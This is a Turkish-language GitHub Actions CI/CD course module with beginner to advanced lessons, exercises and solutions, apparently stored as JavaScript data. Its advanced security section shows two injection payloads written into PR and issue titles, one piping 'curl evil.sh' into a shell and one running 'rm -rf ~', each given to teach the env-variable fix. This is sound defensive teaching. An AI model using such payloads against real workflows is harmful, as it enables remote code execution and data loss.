S2S.tr({
id: "cicd",
title: "GitHub Actions ile CI/CD",
blurb: "Testlerini, linter'larını ve küçük pipeline kontrollerini her push ve pull request'te otomatik çalıştır, sonra sürümleri elle uğraşmadan derleyip yayınla.",
tiers: {

beginner: String.raw`
@time 4–6 sa
@goal Sürekli entegrasyonu ve main'i neden koruduğunu açıkla
@goal Bir GitHub Actions iş akışı dosyasının parçalarını oku
@goal Her push ve pull request'te testleri ve bir linter'ı çalıştır
@goal Başarısız bir job'un log'unu bul ve oku
@goal README'ye bir durum rozeti (badge) ekle

## CI nedir
**Sürekli entegrasyon** (continuous integration), her değişikliğin sadece dizüstünde değil, temiz bir makinede otomatik olarak kontrol edilmesi demektir. Testler başarısız olursa pull request, §main§'e bir şey ulaşmadan önce kırmızı bir çarpı gösterir. **Sürekli teslim/dağıtım (CD)** bir adım öteye gider: paketleri, container'ları veya web sitelerini otomatik olarak derleyip yayınlamak.

GitHub Actions **iş akışlarını** (workflow) çalıştırır: §.github/workflows/§ içindeki YAML dosyaları. Herkese açık repository'ler için GitHub'ın sağladığı runner'larda ücretsizdir (özel repository'ler aylık dakika kotası alır).

## Bir iş akışının anatomisi
~~~yaml
# .github/workflows/tests.yml
name: tests                      # Actions sekmesinde görünür

on:                              # NE ZAMAN çalışacak
  push:
    branches: [main]
  pull_request:

jobs:
  test:                          # bir job tek, temiz bir makinede çalışır
    runs-on: ubuntu-latest
    steps:                       # sırayla çalışır
      - uses: actions/checkout@v4          # repository'nin kodunu al
      - uses: actions/setup-python@v5      # Python'u kur
        with:
          python-version: "3.12"
      - name: Install
        run: pip install -e ".[dev]"
      - name: Lint
        run: ruff check .
      - name: Test
        run: pytest -v
~~~
¦ Anahtar ¦ Anlamı
¦ §on§ ¦ iş akışını tetikleyen olaylar: push, pull_request, schedule, workflow_dispatch (elle çalıştırma düğmesi), release
¦ §jobs§ ¦ bağımsız birimler; biri diğerine §needs§ ile bağlı değilse paralel çalışırlar
¦ §runs-on§ ¦ makine tipi: §ubuntu-latest§, §macos-latest§, §windows-latest§
¦ §steps§ ¦ ya §uses:§ (hazır bir action) ya da §run:§ (shell komutları)
¦ §with§ ¦ bir action'ın girdileri
!> YAML girintiye duyarlıdır ve sadece boşluk kullanır. Yanlış bir girinti "mapping values are not allowed here" gibi hatalar verir. Çoğu editör (GitHub Actions eklentili VS Code) hataları sen push etmeden önce vurgular.

## Bir çalıştırma başarısız olduğunda
1. **Actions** sekmesini (veya PR'daki kırmızı çarpıyı) aç ve başarısız job'a tıkla.
2. Kırmızı adımı genişlet; log'u son satırdan değil, **ilk hatadan** itibaren oku.
3. Aynı komutla yerelde tekrar üret (§pytest -v§). Çoğu hata sadece senin makinende çalışan şeylerdir: §pyproject.toml§'de eksik bir bağımlılık, commit'lenmemiş bir dosya, mutlak bir yol.
4. Düzelt, commit'le, push et: iş akışı tekrar çalışır.

## Rozet
Mevcut durumu göstermek için bunu README'ne ekle:
~~~text
![tests](https://github.com/<user>/<repo>/actions/workflows/tests.yml/badge.svg)
~~~

@ex
Her push'ta shell betiklerin için §bash tests/run.sh§'ı çalıştıran ve onları ShellCheck ile de kontrol eden bir iş akışı yaz.
@hint
ShellCheck Ubuntu runner'larında önceden kuruludur. Checkout'tan sonra iki §run§ adımı.
@sol
~~~yaml
name: shell
on: [push, pull_request]
jobs:
  check:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - run: shellcheck scripts/*.sh
      - run: bash tests/run.sh
~~~

@ex
Testlerin yerelde geçiyor ama CI §ModuleNotFoundError: No module named 'pandas'§ ile başarısız oluyor. Sorun ne ve nerede düzeltirsin?
@hint
CI boş bir makineden başlar. Paket listesini nereden alıyor?
@sol
pandas dizüstünde kurulu ama bağımlılık olarak bildirilmemiş. Onu §pyproject.toml§'de §dependencies§'e ekle (veya iş akışın hangisinden kuruyorsa §requirements.txt§ / §environment.yml§'ye). CI az önce bir tekrarlanabilirlik hatasını ortaya çıkardı.

@ex
Mevcut bir iş akışına elle "Run workflow" düğmesi ve her pazartesi 06:00 UTC'de haftalık bir çalıştırma ekle.
@hint
§on§ altında iki tetikleyici daha: §workflow_dispatch§ ve cron sözdizimli §schedule§.
@sol
~~~yaml
on:
  push:
    branches: [main]
  pull_request:
  workflow_dispatch:
  schedule:
    - cron: "0 6 * * 1"    # dakika saat gün ay haftanın-günü (UTC)
~~~
Haftalık çalıştırmalar, sen hiçbir şeyi değiştirmesen bile bağımlılıkların yeni sürümlerinin yol açtığı bozulmaları yakalar.

@ex
Tüm döngüyü terminalden yap: iş akışı dosyasını hatalara karşı kontrol et, commit'le ve push et, sonra çalıştırmayı bitene kadar takip et ve başarısız olan her şeyin log'unu yazdır.
@hint
actionlint iş akışı dosyalarını yerelde kontrol eder. GitHub CLI'da (§gh§; bir kez §gh auth login§ ile giriş yap) §gh run list§, §gh run watch§ ve §gh run view --log-failed§ var.
@sol
~~~bash
actionlint                                   # sessizse sorun yok demektir
git add .github/workflows/tests.yml
git commit -m "Add tests workflow"
git push
gh run list --limit 3
gh run watch                                 # çalıştırmayı seç; canlı ilerleme
gh run view --log-failed                     # sadece başarısız adımların log'ları
~~~

@ex
CI başarısız ama dizüstünde her şey çalışıyor. CI koşullarını terminalde yeniden oluştur: sadece projenin bildirdiği bağımlılıklardan kurulmuş yepyeni bir ortam, ardından iş akışının çalıştırdığı aynı komutlar.
@hint
Geçici bir klasördeki yeni bir venv, dizüstü ortamının zamanla topladığı hiçbir şeye sahip değildir.
@sol
~~~bash
python -m venv /tmp/ci-venv
source /tmp/ci-venv/bin/activate
pip install -e ".[dev]"
ruff check . && pytest -v
deactivate && rm -rf /tmp/ci-venv
~~~
Ayrıca §git status --ignored§ çalıştır: diskinde olan ama ignore edilmiş ya da hiç commit'lenmemiş bir dosya klasik bir sebeptir.

@project
seqtools repository'ne bir test iş akışı ekle: ruff ile lint, pytest çalıştırma, main'e push'ta ve pull request'lerde tetiklenme. Bilerek başarısız olan bir testle bir pull request aç, kırmızı kontrole ve log'a bak, sonra aynı PR'da düzelt. Durum rozetini README'ye ekle.

@res docs | GitHub Actions: Quickstart | https://docs.github.com/en/actions/writing-workflows/quickstart | Beş dakikada ilk iş akışın.
@res docs | Workflow syntax reference | https://docs.github.com/en/actions/writing-workflows/workflow-syntax-for-github-actions | Her anahtar açıklamalı.
@res docs | Building and testing Python | https://docs.github.com/en/actions/use-cases-and-examples/building-and-testing/building-and-testing-python | Resmi Python örneği.
@res course | GitHub Skills: Hello GitHub Actions | https://github.com/skills/hello-github-actions | Gerçek bir repository içinde etkileşimli kurs.
@res tool | actionlint | https://github.com/rhysd/actionlint | İş akışı dosyalarındaki hataları sen push etmeden bulur.
@res docs | GitHub CLI manual: gh run | https://cli.github.com/manual/gh_run | İş akışı çalıştırmalarını terminalden listele, izle, yeniden çalıştır ve indir.
@res book | The Turing Way: continuous integration | https://book.the-turing-way.org/reproducible-research/ci | CI'ın araştırma kodu için neden önemli olduğu, örneklerle.
@res blog | Simon Willison's TILs on GitHub Actions | https://til.simonwillison.net/github-actions | Gerçek projelerden onlarca kısa, pratik not.

@check CI'ı ve kontrollerin neden pull request'lerde çalıştığını açıklayabiliyorum
@check Bir iş akışı dosyasını okuyup tetikleyicilerini, job'larını ve adımlarını söyleyebiliyorum
@check Repository'm her push ve PR'da lint ve testleri çalıştırıyor
@check Başarısız bir job'u log'undan ayıklıyor ve yerelde tekrar üretiyorum
@check workflow_dispatch ve schedule tetikleyicilerini kullanıyorum
@check README'm bir CI durum rozeti gösteriyor
@check İş akışı dosyalarını push etmeden önce actionlint ile kontrol ediyorum
@check Çalıştırmaları terminalden §gh run§ ile takip edip inceliyorum
`,

intermediate: String.raw`
@time 5–7 sa
@goal Bir matris ile Python sürümleri ve işletim sistemleri arasında test et
@goal İş akışlarını önbellekleme ile hızlandır
@goal Artifact'ler ve job bağımlılıklarıyla job'lar arasında veri aktar
@goal Secret'ları ve izinleri güvenle kullan
@goal CI'da küçük bir pipeline'ı veya conda tabanlı bir testi çalıştır

## Matris derlemeleri
~~~yaml
jobs:
  test:
    runs-on: $\{{ matrix.os }}
    strategy:
      fail-fast: false
      matrix:
        os: [ubuntu-latest, macos-latest]
        python-version: ["3.10", "3.12", "3.13"]
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-python@v5
        with:
          python-version: $\{{ matrix.python-version }}
          cache: pip                    # indirilen wheel'leri önbelleğe alır
      - run: pip install -e ".[dev]"
      - run: pytest
~~~
Bu 6 job oluşturur (2 işletim sistemi × 3 Python sürümü). §fail-fast: false§ diğer job'ların bitmesine izin verir, böylece başarısız olan her kombinasyonu görürsün. §$\{{ ... }}§ **ifade** (expression) sözdizimidir: §matrix§, §github§, §secrets§ ve §env§ gibi bağlamlardan değer okur.

## Daha hızlı çalıştırmalar: önbellek ve uv
~~~yaml
      - uses: astral-sh/setup-uv@v6
        with:
          enable-cache: true
      - run: uv sync --locked          # uv.lock güncel değilse başarısız olur
      - run: uv run pytest
~~~
conda araçları için bir §environment.yml§ ile §conda-incubator/setup-miniconda§ veya §mamba-org/setup-micromamba§ kullan; ikisi de önbelleklemeyi destekler.

## Birbirine bağlı job'lar ve artifact'ler
~~~yaml
jobs:
  test:
    runs-on: ubuntu-latest
    steps: [ ... ]
  report:
    needs: test                         # sadece test başarılı olunca çalışır
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - run: python make_report.py --out report.html
      - uses: actions/upload-artifact@v4
        with:
          name: qc-report
          path: report.html
          retention-days: 14
~~~
Artifact'ler çalıştırmanın özet sayfasında indirilmek üzere görünür. Başka bir job onları §actions/download-artifact@v4§ ile alır.

## Secret'lar ve izinler
~~~yaml
permissions:
  contents: read                         # GITHUB_TOKEN için en az yetki

jobs:
  fetch:
    runs-on: ubuntu-latest
    steps:
      - run: python fetch_data.py
        env:
          NCBI_API_KEY: $\{{ secrets.NCBI_API_KEY }}
~~~
Secret'ları Settings → Secrets and variables → Actions altında ekle. Log'larda maskelenirler ve fork'lardan gelen pull request'lerin tetiklediği iş akışlarına **verilmezler**.
!> Secret'ları asla yazdırma, asla YAML dosyasının içine koyma ve §pull_request_target§'a dikkat et: fork'lardan gelen kodu secret'larla çalıştırır ve repository'lerin ele geçirilmesinin yaygın bir yoludur.

## CI'da bir pipeline'ı test etmek
~~~yaml
  nextflow-test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-java@v4
        with: { distribution: temurin, java-version: "17" }
      - uses: nf-core/setup-nextflow@v2
      - run: nextflow run . -profile test,docker --outdir results
~~~
nf-core pipeline'ları her pull request'te tam olarak bu tür bir job'u (artı nf-test) küçük bir test veri seti ve Docker ile çalıştırır.

¦ Bağlam ¦ Örnek değer
¦ §github.ref_name§ ¦ branch veya tag adı, ör. §main§ veya §v1.0.0§
¦ §github.sha§ ¦ derlenen commit hash'i
¦ §github.event_name§ ¦ §push§, §pull_request§, …
¦ §runner.os§ ¦ §Linux§, §macOS§, §Windows§
¦ §matrix.<key>§ ¦ mevcut matris değeri

@ex
İş akışın her branch'e yapılan her push'ta ve ayrıca PR için çalışıyor, yani her değişiklik iki kez çalışıyor. Tetikleyicileri düzelt.
@hint
§push§'u §main§ ile sınırla; geri kalan her şey için §pull_request§'i tut.
@sol
~~~yaml
on:
  push:
    branches: [main]
  pull_request:
~~~
İsteğe bağlı olarak eski çalıştırmaları iptal etmek için §concurrency§ ekle:
~~~yaml
concurrency:
  group: $\{{ github.workflow }}-$\{{ github.ref }}
  cancel-in-progress: true
~~~

@ex
Testlerini Python 3.10 ve 3.13'te ama sadece Ubuntu'da çalıştır, artı macOS'ta 3.13 ile fazladan bir job.
@hint
§include§ içeren bir matris tek tek ekstra kombinasyonlar ekler.
@sol
~~~yaml
strategy:
  matrix:
    os: [ubuntu-latest]
    python-version: ["3.10", "3.13"]
    include:
      - os: macos-latest
        python-version: "3.13"
~~~

@ex
Bir iş akışının anahtar gerektiren bir API'dan indirme yapması gerekiyor. Anahtarı nerede saklarsın ve adım onu nasıl okur?
@hint
Repository secret'ı, sonra bir §env§ bloğunda §secrets.<NAME>§.
@sol
Secret'ı Settings → Secrets and variables → Actions'ta oluştur (ör. §API_KEY§). Adımda:
~~~yaml
- run: python download.py
  env:
    API_KEY: $\{{ secrets.API_KEY }}
~~~
Betik §os.environ["API_KEY"]§'yi okur. Repository'de gizli hiçbir şey görünmez.

@ex
Tarayıcıyı açmadan: bir API anahtarını repository secret'ı olarak kaydet, §main§ üzerinde §report.yml§'nin bir §workflow_dispatch§ çalıştırmasını başlat, bitmesini bekle ve §qc-report§ artifact'ini indir.
@hint
§gh secret set NAME§ değeri ekrana basmadan sorar. §gh workflow run§ bir çalıştırma başlatır; §gh run download§ artifact'leri getirir.
@sol
~~~bash
gh secret set NCBI_API_KEY             # sorulduğunda değeri yapıştır
gh workflow run report.yml --ref main
gh run watch                           # yeni çalıştırmayı seç
gh run download -n qc-report           # mevcut klasöre indirir
ls qc-report* report.html 2>/dev/null
~~~
Bir job geçici bir sebeple (ağ) başarısız olduysa §gh run rerun RUN_ID --failed§ sadece başarısız job'ları tekrarlar.

@ex
Bir iş akışı değişikliğini test etmek için sırf push etmek yavaş. §test§ job'unu, bir pull request açılmış gibi kendi makinende act ile çalıştır.
@hint
act (nektos/act) iş akışlarını yerelde Docker container'larında çalıştırır. Ona olay adını ve job id'siyle §-j§'yi ver.
@sol
~~~bash
act -l                         # bulduğu job'ları listele
act pull_request -j test       # test job'unu bir PR olayı için çalıştır
act pull_request -j test -s API_KEY="$API_KEY"   # bir secret geçir
~~~
act'in imajları GitHub'ın runner'larından farklıdır (daha az önceden kurulu araç); bu yüzden yerelde yeşil bir sonuç hızlı bir kontroldür, garanti değil.

@project
seqtools CI'ını genişlet: iki işletim sistemi ve üç Python sürümü üzerinde bir matris, önbellekli ve §--locked§ uv, bir HTML veya Markdown QC raporu derleyip artifact olarak yükleyen ayrı bir job, §permissions: contents: read§ ve §concurrency§ ile iptal. Bir Nextflow pipeline'ın varsa onu küçük bir test profiliyle çalıştıran bir job ekle.

@res docs | Using a matrix for your jobs | https://docs.github.com/en/actions/writing-workflows/choosing-what-your-workflow-does/running-variations-of-jobs-in-a-workflow | include, exclude, fail-fast.
@res docs | Caching dependencies | https://docs.github.com/en/actions/writing-workflows/choosing-what-your-workflow-does/caching-dependencies-to-speed-up-workflows | Önbelleğin nasıl çalıştığı ve sınırları.
@res docs | Using secrets in GitHub Actions | https://docs.github.com/en/actions/security-for-github-actions/security-guides/using-secrets-in-github-actions | Secret oluşturma ve kullanma.
@res docs | uv: using uv in GitHub Actions | https://docs.astral.sh/uv/guides/integration/github/ | Resmi setup-uv örnekleri.
@res docs | setup-micromamba | https://github.com/mamba-org/setup-micromamba | CI'da conda ortamları.
@res tool | act | https://github.com/nektos/act | GitHub Actions iş akışlarını yerelde Docker'da çalıştır.
@res blog | Python in GitHub Actions (Hynek Schlawack) | https://hynek.me/articles/python-github-actions/ | Bir proje bakımcısının Python CI için görüşlü kurulumu.
@res docs | GitHub CLI manual | https://cli.github.com/manual/ | Her §gh§ komutu: secret'lar, iş akışları, çalıştırmalar, sürümler.

@check Matris derlemeleri yazıyor ve hangi kombinasyonun başarısız olduğunu okuyorum
@check Bağımlılıkları önbelleğe alıyor ve önbellek anahtarının neye bağlı olduğunu biliyorum
@check Job'lar arasında artifact'ler ve needs ile dosya aktarıyorum
@check Anahtarları secret olarak saklıyor ve en az yetkili izinleri ayarlıyorum
@check Makul tetikleyiciler ve concurrency ile çift çalıştırmalardan kaçınıyorum
@check CI'da küçük bir pipeline veya entegrasyon testi çalıştırıyorum
@check §gh§ ile secret ayarlıyor, iş akışı başlatıyor ve artifact indiriyorum
@check İş akışı değişikliklerini push etmeden önce act ile yerelde deniyorum
`,

advanced: String.raw`
@time 6–8 sa
@goal Sürümleri otomatikleştir: sürüm tag'leri, değişiklik günlükleri ve yayınlanan paketler
@goal CI'dan container imajları derle ve push et
@goal Yeniden kullanılabilir iş akışları ve composite action'lar yaz
@goal İş akışlarını tedarik zinciri saldırılarına karşı sağlamlaştır
@goal Dokümantasyonu veya statik bir siteyi otomatik dağıt

## Tag ile sürüm çıkarmak
~~~yaml
name: release
on:
  push:
    tags: ["v*"]                   # ör. git tag v0.3.0 && git push origin v0.3.0

jobs:
  pypi:
    runs-on: ubuntu-latest
    environment: pypi              # isteğe bağlı elle onay ve koruma kuralları
    permissions:
      id-token: write              # trusted publishing (OIDC) için gerekli
    steps:
      - uses: actions/checkout@v4
      - uses: astral-sh/setup-uv@v6
      - run: uv build
      - uses: pypa/gh-action-pypi-publish@release/v1
~~~
**Trusted publishing**, PyPI'ın yüklemenin bu repository ve iş akışından geldiğini OpenID Connect üzerinden doğrulamasını sağlar: hiçbir yerde API token'ı saklanmaz. Trusted publisher'ı PyPI'da bir kez ayarla.

## Container imajları derlemek
~~~yaml
  image:
    runs-on: ubuntu-latest
    permissions:
      contents: read
      packages: write
    steps:
      - uses: actions/checkout@v4
      - uses: docker/login-action@v3
        with:
          registry: ghcr.io
          username: $\{{ github.actor }}
          password: $\{{ secrets.GITHUB_TOKEN }}
      - uses: docker/metadata-action@v5
        id: meta
        with:
          images: ghcr.io/$\{{ github.repository }}
      - uses: docker/build-push-action@v6
        with:
          push: true
          tags: $\{{ steps.meta.outputs.tags }}
          labels: $\{{ steps.meta.outputs.labels }}
~~~
Metadata action'ı §v0.3.0§ gibi bir tag'i imaj tag'lerine (§0.3.0§, §0.3§, …) çevirir. Pipeline'ın sonra §ghcr.io/<user>/<repo>:0.3.0§'a başvurabilir.

## Kopyala-yapıştır yerine yeniden kullan
¦ Mekanizma ¦ Nedir ¦ Ne zaman kullanılır
¦ yeniden kullanılabilir iş akışı ¦ §uses: org/repo/.github/workflows/x.yml@ref§ ile çağrılan koca bir iş akışı ¦ birçok repository aynı job'lara ihtiyaç duyduğunda
¦ composite action ¦ §action.yml§ içinde paketlenmiş birkaç adım ¦ job'lar içinde tekrarlanan adım dizileri
¦ matris ¦ tek job tanımı, birçok varyasyon ¦ aynı adımlar, farklı parametreler
~~~yaml
# .github/workflows/python-ci.yml (yeniden kullanılabilir)
on:
  workflow_call:
    inputs:
      python-version: { type: string, default: "3.12" }
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: actions/setup-python@v5
        with: { python-version: "$\{{ inputs.python-version }}" }
      - run: pip install -e ".[dev]" && pytest
~~~
~~~yaml
# başka bir repository'deki çağıran
jobs:
  ci:
    uses: myorg/ci-templates/.github/workflows/python-ci.yml@v1
    with: { python-version: "3.13" }
~~~

## Tedarik zinciri güvenliği
- Her iş akışının en üstünde, §contents: read§'den başlayarak §permissions§ ayarla.
- **Üçüncü taraf action'ları tam bir commit SHA'sına sabitle** (§uses: owner/action@<40-karakterlik-sha> # v1.2.3§). Tag'ler taşınabilir; 2025'te popüler bir action tam olarak bu şekilde ele geçirildi. Dependabot SHA sabitlemelerini güncel tutabilir.
- Güvenilmeyen metni (PR başlıkları, branch adları, issue gövdeleri) asla doğrudan §run:§ betiklerine yerleştirme; §env:§ üzerinden geçir ve tırnak içine al.
- Yayınlama ve dağıtım job'ları için zorunlu onaylayıcıları olan environment'lar kullan.
~~~yaml
# savunmasız: "; curl evil.sh | sh" gibi bir PR başlığı kod olarak çalışır
- run: echo "$\{{ github.event.pull_request.title }}"
# güvenli:
- run: echo "$TITLE"
  env:
    TITLE: $\{{ github.event.pull_request.title }}
~~~
!> §pull_request_target§ ve §workflow_run§ yazma izinleri ve secret'larla çalışır. Bunların içinde bir fork'un kodunu asla checkout edip çalıştırma.

## Otomatik dokümantasyon ve bağımlılık güncellemeleri
~~~yaml
# .github/dependabot.yml
version: 2
updates:
  - package-ecosystem: github-actions
    directory: "/"
    schedule: { interval: weekly }
  - package-ecosystem: pip
    directory: "/"
    schedule: { interval: weekly }
~~~
Dokümantasyonu GitHub Pages ile dağıt: bir job'da MkDocs veya Quarto ile derle, sonra §actions/upload-pages-artifact§ ve §actions/deploy-pages§ (izinler §pages: write§, §id-token: write§).

@ex
Bir §v*§ tag'inde önce testleri çalıştıran ve PyPI'a sadece testler geçerse yayınlayan bir iş akışı oluştur.
@hint
İki job; yayınlama job'u test job'una §needs§ ile bağlı.
@sol
~~~yaml
on:
  push:
    tags: ["v*"]
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: astral-sh/setup-uv@v6
      - run: uv run --extra dev pytest
  publish:
    needs: test
    runs-on: ubuntu-latest
    environment: pypi
    permissions: { id-token: write }
    steps:
      - uses: actions/checkout@v4
      - uses: astral-sh/setup-uv@v6
      - run: uv build
      - uses: pypa/gh-action-pypi-publish@release/v1
~~~

@ex
Bu adımı incele ve güvenlik sorununu düzelt: §run: ./greet.sh "$\{{ github.event.issue.title }}"§.
@hint
İfade, shell çalışmadan önce betik metninin içine yerleştirilir.
@sol
§"; rm -rf ~; echo "§ içeren bir issue başlığı komutun bir parçası olur (script injection). Onu bir ortam değişkeni üzerinden geçir:
~~~yaml
- run: ./greet.sh "$ISSUE_TITLE"
  env:
    ISSUE_TITLE: $\{{ github.event.issue.title }}
~~~

@ex
Üç repository aynı 40 satırlık lint-ve-test iş akışını kopyalıyor. Tekrarı azalt.
@hint
Onu tek bir repository'ye, girdileri olan yeniden kullanılabilir bir iş akışı olarak taşı ve tag'le.
@sol
Ortak bir repository'de §on: workflow_call§ ve girdileri (Python sürümü, ekstra kurulum argümanları) olan §.github/workflows/python-ci.yml§ oluştur; §v1§ olarak tag'le. Her repository'nin iş akışı §uses: org/repo/.github/workflows/python-ci.yml@v1§ içeren 6 satırlık bir çağırana dönüşür. Güncellemeler tek yerde olur; çağıranlar hazır olunca §v2§'ye geçer.

@ex
İş akışlarındaki §actions/checkout@v4§'ü tam bir commit SHA'sına sabitle; SHA'yı bulmak için sadece terminali kullan, sonra iş akışlarını başka güvenlik sorunlarına karşı tara.
@hint
§git ls-remote§ herhangi bir uzak repository'nin ref'lerini clone'lamadan listeler. Annotated tag'lerde §^{}§ ile biten satır commit'tir. zizmor iş akışı dosyalarını denetler.
@sol
~~~bash
git ls-remote --tags https://github.com/actions/checkout 'v4*' | tail -4
# <sha>  refs/tags/v4.2.2
# <sha>  refs/tags/v4.2.2^{}   <- varsa bunu kullan (commit)
~~~
~~~yaml
- uses: actions/checkout@<40-karakterlik-sha>   # v4.2.2
~~~
~~~bash
uvx zizmor .github/workflows/
~~~
Sürümü bir yorumda tut ki insanlar ve Dependabot SHA'nın ne anlama geldiğini bilsin.

@ex
Bir sürümü tamamen terminalden çıkar: §pyproject.toml§'deki sürümü artır, commit'le, annotated bir tag oluştur, sürüm iş akışı çalışsın diye tag'i push et ve otomatik notlarla bir GitHub Release oluştur.
@hint
Annotated tag'ler §git tag -a§ kullanır. Tag'ler düz bir §git push§ ile gönderilmez. §gh release create§ merge edilmiş pull request'lerden notlar yazabilir.
@sol
~~~bash
sed -i 's/^version = "0.2.0"/version = "0.3.0"/' pyproject.toml
git commit -am "Release 0.3.0"
git tag -a v0.3.0 -m "seqtools 0.3.0"
git push origin main
git push origin v0.3.0             # on: push: tags: ["v*"] tetiklenir
gh run watch
gh release create v0.3.0 --generate-notes
~~~
macOS'ta §sed -i§ boş bir sonek ister: §sed -i '' 's/.../.../' pyproject.toml§.

@project
seqtools için eksiksiz bir sürüm pipeline'ı kur: PR'larda testler; bir sürüm tag'inde trusted publishing ile TestPyPI'a veya PyPI'a derleyip yayınla, GHCR'ye bir container imajı derleyip push et, notlarıyla bir GitHub Release oluştur ve MkDocs dokümantasyonunu GitHub Pages'e dağıt. Tüm üçüncü taraf action'ları commit SHA'larına sabitle, job başına en az yetkili izinleri ayarla ve action'lar ile Python bağımlılıkları için Dependabot'u etkinleştir.

@res docs | Security hardening for GitHub Actions | https://docs.github.com/en/actions/security-for-github-actions/security-guides/security-hardening-for-github-actions | İzinler, SHA sabitleme, script injection.
@res docs | Reusing workflows | https://docs.github.com/en/actions/sharing-automations/reusing-workflows | workflow_call, girdiler ve secret'lar.
@res docs | PyPI: trusted publishers | https://docs.pypi.org/trusted-publishers/ | CI'dan token'sız yayınlama.
@res docs | Docker: GitHub Actions | https://docs.docker.com/build/ci/github-actions/ | İmaj derleme ve push, önbellek, çoklu platform.
@res docs | GitHub Pages with Actions | https://docs.github.com/en/pages/getting-started-with-github-pages/using-custom-workflows-with-github-pages | Bir iş akışından site dağıtma.
@res tool | zizmor | https://github.com/zizmorcore/zizmor | İş akışlarındaki güvenlik sorunlarını bulan statik analiz.
@res blog | Preventing pwn requests (GitHub Security Lab) | https://securitylab.github.com/resources/github-actions-preventing-pwn-requests/ | pull_request_target'ın nasıl kötüye kullanıldığı ve çözümleri.
@res docs | Semantic Versioning 2.0.0 | https://semver.org/ | MAJOR.MINOR.PATCH'in kullanıcılarına ne vaat ettiği.

@check Bir tag'den trusted publishing ile paket yayınlıyorum
@check CI'dan bir container imajı derleyip push ediyorum
@check Kopyalar yerine yeniden kullanılabilir iş akışları veya composite action'lar kullanıyorum
@check Üçüncü taraf action'ları commit SHA'larına sabitliyor ve en az yetkili izinleri ayarlıyorum
@check Güvenilmeyen girdiyi asla doğrudan run betiklerine yerleştirmiyorum
@check Dependabot action'larımı ve bağımlılıklarımı güncel tutuyor
@check Dokümantasyon GitHub Pages'e otomatik dağıtılıyor
@check Action SHA'larını terminalden bulup iş akışlarını denetliyorum
@check git ve gh ile terminalden tag'leyip sürüm yayınlıyorum
`
}
});
